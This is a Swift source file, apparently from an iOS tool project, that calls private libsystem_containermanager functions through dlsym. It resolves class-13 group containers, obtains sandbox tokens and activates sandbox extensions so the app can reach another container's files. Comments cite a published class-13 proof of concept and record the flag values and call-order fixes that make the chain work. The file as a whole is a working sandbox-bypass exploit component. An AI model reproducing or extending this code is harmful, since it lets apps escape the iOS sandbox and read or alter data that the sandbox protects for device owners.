// ============================================================
// iDevicePro TEAM
// DEVELOPER: SHERZOD99
// ============================================================

import Foundation

/// The `libsystem_containermanager` calls, resolved at runtime.
///
/// The library is private: it has no headers an app can compile against, so
/// every entry point is looked up with `dlsym` and called through a function
/// pointer whose signature is written out here.
///
/// ## The call sequence
///
///     container_query_create()
///     container_query_set_class(query, 13)
///     container_query_set_group_identifiers(query, xpc_string)
///     container_query_operation_set_flags(query, 0x8100000000)
///     container_query_operation_set_part(query, 0)
///     container_query_get_single_result(query)   -> borrowed
///     container_object_copy(borrowed)            -> object   (owned)
///     container_object_get_path(object)          -> path
///     container_copy_sandbox_token(object)       -> char*    (malloc'd)
///     container_object_sandbox_extension_activate(object, false)
///     ... work ...
///     container_object_free(object)              -> revokes the extension
///
/// ## Why the copy, and why the activate call
///
/// The published class-13 PoC (`0xjohnnydev/MobileHouseArrest-PoC`, `poc.m`,
/// `run_mobilegestalt_class13_poc`) is the reference for this request, and it
/// does three things this file used to get wrong:
///
///   1. `container_query_get_single_result` returns a **borrowed** object that
///      dies with the query.  The PoC copies it with `container_object_copy`
///      before touching it, and every later call - path, token, activate, free -
///      goes through the copy.
///   2. The extension is activated with
///      `container_object_sandbox_extension_activate(object, false)`, not by
///      feeding the token to `sandbox_extension_consume`.  The PoC frees the
///      token immediately after checking it is non-empty and never consumes it.
///   3. `container_object_free` is what revokes the extension, so it is called
///      after the work is done - not before, and not never.
///
/// `sandbox_extension_consume` is kept as a second route: it is the generic
/// libsystem_sandbox entry point and some builds answer it when the MCM-native
/// call does not.  It is only tried when the native call fails, and the log says
/// which one worked.
///
/// ## The constants
///
///   * `container_query_set_group_identifiers` takes a **single xpc string**,
///     not an array.  The name says "identifiers" plural but the argument is one
///     object; an array matches nothing.
///   * The flags for class 13 are `0x8100000000`.  `0x900000000` is the class-2
///     app-data mask, and a wrong mask resolves no result at all - which reads
///     exactly like "no such container".
///   * The part is `0` for the whole container and `3` for `Library/Caches`.
///     The state file is at `Library/Preferences`, inside the whole container.
///   * `container_copy_sandbox_token` returns a **malloc'd C string**, not an
///     xpc object.  Releasing it with `xpc_release` corrupts the heap, which is
///     why an earlier build saw the token come back nil.
struct ContainerManager {

    // MARK: - Types

    private typealias QueryCreate = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias QuerySetClass = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QuerySetIdentifiers = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias QuerySetGroupIdentifiers = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias QuerySetFlags = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QuerySetPart = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QueryGetSingleResult = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias QueryFree = @convention(c) (UnsafeMutableRawPointer?) -> Void
    private typealias QueryGetLastError = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias ErrorGetMessage = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
    private typealias ErrorGetPosix = @convention(c) (UnsafeMutableRawPointer?) -> Int32
    private typealias ObjectCopy = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias ObjectFree = @convention(c) (UnsafeMutableRawPointer?) -> Void
    private typealias ObjectGetPath = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
    private typealias ObjectActivate = @convention(c) (UnsafeMutableRawPointer?, Bool) -> Bool
    private typealias CopySandboxToken = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    private typealias SandboxConsume = @convention(c) (UnsafePointer<CChar>) -> Int64
    private typealias XPCStringCreate = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
    private typealias XPCRelease = @convention(c) (UnsafeMutableRawPointer?) -> Void

    // MARK: - Symbols

    private let queryCreate: QueryCreate
    private let querySetClass: QuerySetClass
    private let querySetIdentifiers: QuerySetIdentifiers
    private let querySetGroupIdentifiers: QuerySetGroupIdentifiers
    private let querySetFlags: QuerySetFlags
    private let querySetPart: QuerySetPart
    private let queryGetSingleResult: QueryGetSingleResult
    private let queryFree: QueryFree
    private let queryGetLastError: QueryGetLastError?
    private let errorGetMessage: ErrorGetMessage?
    private let errorGetPosix: ErrorGetPosix?
    private let objectCopy: ObjectCopy
    private let objectFree: ObjectFree
    private let objectGetPath: ObjectGetPath
    private let objectActivate: ObjectActivate?
    private let copySandboxToken: CopySandboxToken
    private let sandboxConsume: SandboxConsume
    private let xpcStringCreate: XPCStringCreate
    private let xpcRelease: XPCRelease

    // MARK: - Loading

    /// Load the library and resolve every entry point.
    ///
    /// The error accessors are optional: they exist to explain a refusal, and a
    /// build that lacks them should still be able to try the query.  The
    /// activate call is optional for the same reason - the consume route is
    /// tried when it is missing.
    init() throws {
        let path = "/usr/lib/system/libsystem_containermanager.dylib"
        guard let handle = dlopen(path, RTLD_NOW) else {
            let reason = dlerror().map { String(cString: $0) } ?? "dlopen returned nil"
            throw ContainerAccess.AccessError.libraryUnavailable(reason)
        }

        func symbol<T>(_ name: String, as type: T.Type) throws -> T {
            guard let pointer = dlsym(handle, name) else {
                throw ContainerAccess.AccessError.symbolMissing(name)
            }
            return unsafeBitCast(pointer, to: T.self)
        }

        func optionalSymbol<T>(_ name: String, as type: T.Type) -> T? {
            guard let pointer = dlsym(handle, name) else { return nil }
            return unsafeBitCast(pointer, to: T.self)
        }

        queryCreate = try symbol("container_query_create", as: QueryCreate.self)
        querySetClass = try symbol("container_query_set_class", as: QuerySetClass.self)
        querySetIdentifiers = try symbol("container_query_set_identifiers", as: QuerySetIdentifiers.self)
        querySetGroupIdentifiers = try symbol("container_query_set_group_identifiers", as: QuerySetGroupIdentifiers.self)
        querySetFlags = try symbol("container_query_operation_set_flags", as: QuerySetFlags.self)
        querySetPart = try symbol("container_query_operation_set_part", as: QuerySetPart.self)
        queryGetSingleResult = try symbol("container_query_get_single_result", as: QueryGetSingleResult.self)
        queryFree = try symbol("container_query_free", as: QueryFree.self)
        objectCopy = try symbol("container_object_copy", as: ObjectCopy.self)
        objectFree = try symbol("container_object_free", as: ObjectFree.self)
        objectGetPath = try symbol("container_object_get_path", as: ObjectGetPath.self)
        copySandboxToken = try symbol("container_copy_sandbox_token", as: CopySandboxToken.self)
        sandboxConsume = try symbol("sandbox_extension_consume", as: SandboxConsume.self)
        xpcStringCreate = try symbol("xpc_string_create", as: XPCStringCreate.self)
        xpcRelease = try symbol("xpc_release", as: XPCRelease.self)

        objectActivate = optionalSymbol("container_object_sandbox_extension_activate", as: ObjectActivate.self)
        queryGetLastError = optionalSymbol("container_query_get_last_error", as: QueryGetLastError.self)
        errorGetMessage = optionalSymbol("container_error_get_message", as: ErrorGetMessage.self)
        errorGetPosix = optionalSymbol("container_error_get_posix_errno", as: ErrorGetPosix.self)
    }

    // MARK: - Resolve

    /// One container, by class and identifier.
    ///
    /// The returned `Resolved` carries the **owned** object, because the
    /// extension belongs to it: freeing the object is what revokes the
    /// extension, so the caller holds it until the work is done.
    func resolve(identifier: String,
                 containerClass: ContainerAccess.ContainerClass,
                 part: ContainerAccess.ContainerPart) throws -> ContainerAccess.Resolved {
        guard let query = queryCreate() else {
            throw ContainerAccess.AccessError.queryFailed("container_query_create returned nil")
        }
        defer { queryFree(query) }

        // Class first: the identifier is resolved against the class the query
        // was given, so setting it afterwards matches nothing.
        querySetClass(query, containerClass.rawValue)

        let string = identifier.withCString { xpcStringCreate($0) }
        guard let string else {
            throw ContainerAccess.AccessError.queryFailed("xpc_string_create returned nil")
        }
        defer { xpcRelease(string) }

        if containerClass.isGroup {
            querySetGroupIdentifiers(query, string)
        } else {
            querySetIdentifiers(query, string)
        }

        // Flags and part are not optional: a query without them resolves no
        // result at all, which reads exactly like "no such container".
        querySetFlags(query, containerClass.flags)
        querySetPart(query, part.rawValue)

        guard let borrowed = queryGetSingleResult(query) else {
            throw ContainerAccess.AccessError.noContainer(identifier + describeLastError(query))
        }

        // The result is borrowed: it dies with the query.  Everything below goes
        // through the copy, which is also what owns the extension.
        guard let object = objectCopy(borrowed) else {
            throw ContainerAccess.AccessError.noContainer(identifier + " (the result could not be copied)")
        }

        guard let pathPointer = objectGetPath(object) else {
            objectFree(object)
            throw ContainerAccess.AccessError.noContainer(identifier + " (no path on the result)")
        }
        let path = Self.normalize(String(cString: pathPointer))

        // The token is a malloc'd C string, not an xpc object.  It is checked
        // for content and freed with `free` - releasing a C string with
        // `xpc_release` corrupts the heap, which is why an earlier build saw nil
        // here.
        guard let token = copySandboxToken(object) else {
            objectFree(object)
            throw ContainerAccess.AccessError.tokenFailed("container_copy_sandbox_token returned nil")
        }
        let tokenIsEmpty = token.pointee == 0
        var activated = false
        var route = ""
        var detail = ""

        if tokenIsEmpty {
            detail = "the sandbox token was empty"
        } else {
            // The MCM-native activation, which is the route the published
            // class-13 PoC uses and the one `container_object_free` revokes.
            if let objectActivate {
                activated = objectActivate(object, false)
                route = "activate"
                if !activated {
                    detail = "container_object_sandbox_extension_activate returned false"
                }
            }
            // The generic libsystem_sandbox call, as a second route.
            if !activated {
                let handle = sandboxConsume(UnsafePointer(token))
                activated = handle > 0
                route = "consume"
                if !activated {
                    let line = "sandbox_extension_consume returned \(handle)"
                    detail = detail.isEmpty ? line : detail + "; " + line
                }
            }
        }
        free(token)

        guard activated else {
            objectFree(object)
            throw ContainerAccess.AccessError.tokenFailed(detail)
        }

        return ContainerAccess.Resolved(path: path,
                                        containerClass: containerClass,
                                        part: part,
                                        extended: true,
                                        route: route,
                                        handle: object)
    }

    // MARK: - Release

    /// Free the owned object, which revokes the extension.
    ///
    /// Called once the work is done.  A container that is never released keeps
    /// its extension for the life of the process, which is harmless but untidy -
    /// and it leaks the object.
    func release(_ resolved: ContainerAccess.Resolved) {
        guard let handle = resolved.handle else { return }
        objectFree(handle)
    }

    // MARK: - Helpers

    /// `/var/...` -> `/private/var/...`.
    ///
    /// The container manager answers with whichever form it holds internally,
    /// and the published PoC normalises before comparing.  On iOS `/var` is a
    /// symlink to `/private/var`, so both resolve, but a stable form makes the
    /// log readable and the path comparisons honest.
    static func normalize(_ path: String) -> String {
        if path == "/var" { return "/private/var" }
        if path.hasPrefix("/var/") { return "/private" + path }
        return path
    }

    // MARK: - Diagnostics

    /// The query's own error, as a suffix for the failure message.
    ///
    /// Empty when the library does not export the accessors, so the message
    /// degrades to what it was rather than to a wrong reason.
    private func describeLastError(_ query: UnsafeMutableRawPointer) -> String {
        guard let queryGetLastError, let error = queryGetLastError(query) else { return "" }
        var parts: [String] = []
        if let errorGetMessage, let message = errorGetMessage(error) {
            parts.append(String(cString: message))
        }
        if let errorGetPosix {
            let code = errorGetPosix(error)
            if code != 0 { parts.append("posix \(code)") }
        }
        return parts.isEmpty ? "" : " (" + parts.joined(separator: ", ") + ")"
    }
}

// ============================================================
// iDevicePro TEAM DEVELOPER (SHERZOD99)
// ============================================================
